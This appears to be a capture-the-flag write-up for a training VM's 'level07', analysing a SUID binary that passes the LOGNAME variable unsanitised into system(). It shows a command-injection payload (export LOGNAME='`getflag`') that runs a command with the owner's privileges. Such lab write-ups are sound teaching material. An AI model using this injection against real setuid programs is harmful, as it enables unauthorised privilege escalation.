## 🧩 Solution

### 1️⃣ Check file permissions

Start by listing the directory contents:

```bash id="l07a1"
ls -l
```

You should see:

```id="l07a2"
-rwsr-sr-x 1 flag07 level07 8805 Mar  5  2016 level07
```

Observations:

* The binary is **owned by `flag07`**
* The **SUID bit** is set (`rws`)
* When executed, it runs with **`flag07`’s privileges**

This makes it a candidate for privilege escalation.


### 2️⃣ Copy the binary for analysis (optional)

Transfer the executable to your host machine:

```bash id="l07a3"
scp -P 4242 level07@<vm-ip>:~/level07 .
```

This allows you to inspect it using tools like Ghidra or `strings`.


### 3️⃣ Analyze the binary

Decompiling the binary reveals the following logic:

```c id="l07a4"
char *pcVar1 = getenv("LOGNAME");
asprintf(&local_1c, "/bin/echo %s ", pcVar1);
system(local_1c);
```

### 🔍 What does this mean?

* The program reads the `LOGNAME` environment variable.
* It constructs a command string using `asprintf`.
* It executes that string with `system()`.

⚠️ The input is **not sanitized**, meaning we control part of a shell command executed with `flag07` privileges.

This is a classic **environment variable injection** vulnerability.


### 4️⃣ Exploit the vulnerability

Since the value of `LOGNAME` is inserted directly into a shell command, we can inject a command using backticks or `$()`.

Set the environment variable:

```bash id="l07a5"
export LOGNAME='`getflag`'
```

Now run the vulnerable binary:

```bash id="l07a6"
./level07
```

Because `system()` executes the constructed string, the shell evaluates the backticks and runs:

```bash id="l07a7"
getflag
```

Output:

```id="l07a8"
Check flag. Here is your token : <flag_token>
```